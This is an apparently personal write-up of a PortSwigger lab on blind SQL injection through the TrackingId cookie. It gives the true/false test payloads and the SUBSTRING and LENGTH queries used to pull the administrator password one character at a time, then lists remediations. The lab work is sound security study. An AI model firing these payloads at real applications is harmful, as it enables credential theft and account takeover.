# Lab 09 - SQL Injection: Blind with Conditional Responses

**Platform:** PortSwigger Web Security Academy
**Vulnerability:** Blind SQL Injection - Conditional Responses
**Goal:** Log in as administrator by extracting password via true/false responses

## Vulnerability
Parameter: TrackingId cookie
No data is returned in the response. The app only shows "Welcome back" when the injected condition is TRUE, and hides it when FALSE.

## Method
1. Confirmed injection in TrackingId cookie:
   TrackingId=xyz' AND '1'='1  -> "Welcome back" shown (TRUE)
   TrackingId=xyz' AND '1'='2  -> "Welcome back" hidden (FALSE)

2. Confirmed administrator user exists:
   xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- 

   If TRUE, first character is 'a'. If FALSE, try next character.

3. Brute-forced password length:
   xyz' AND LENGTH((SELECT password FROM users WHERE username='administrator'))>20--

   Adjusted until exact length found.

4. Brute-forced password character-by-character:
   For each position i, tested a-z, 0-9:
   xyz' AND (SELECT SUBSTRING(password,i,1) FROM users WHERE username='administrator')='x'--

   Used Burp Intruder to automate - 1 position x 36 characters = automated true/false checks. Repeated for all positions to rebuild full password.

5. Logged in via /login as administrator with recovered password. Lab marked Solved.

## What I Learned
- Blind SQLi gives no output, only a true/false signal - but that is enough.
- SUBSTRING + conditional response turns a boolean oracle into full data extraction.
- Manual guessing is slow - automation with Intruder / sqlmap is required in real engagements.
- TrackingId / session cookies are also injection points, not just URL parameters.

## Impact
Full account takeover - attacker can extract administrator password without ever seeing database output.

## Fix
1. Parameterized queries / prepared statements - never concatenate cookie values into SQL
2. Do not verify passwords in SQL - fetch user, compare hash in app code
3. Least privilege - web user should not read users table
4. Generic responses - do not change page content based on query success
5. Allow-list validation for TrackingId format
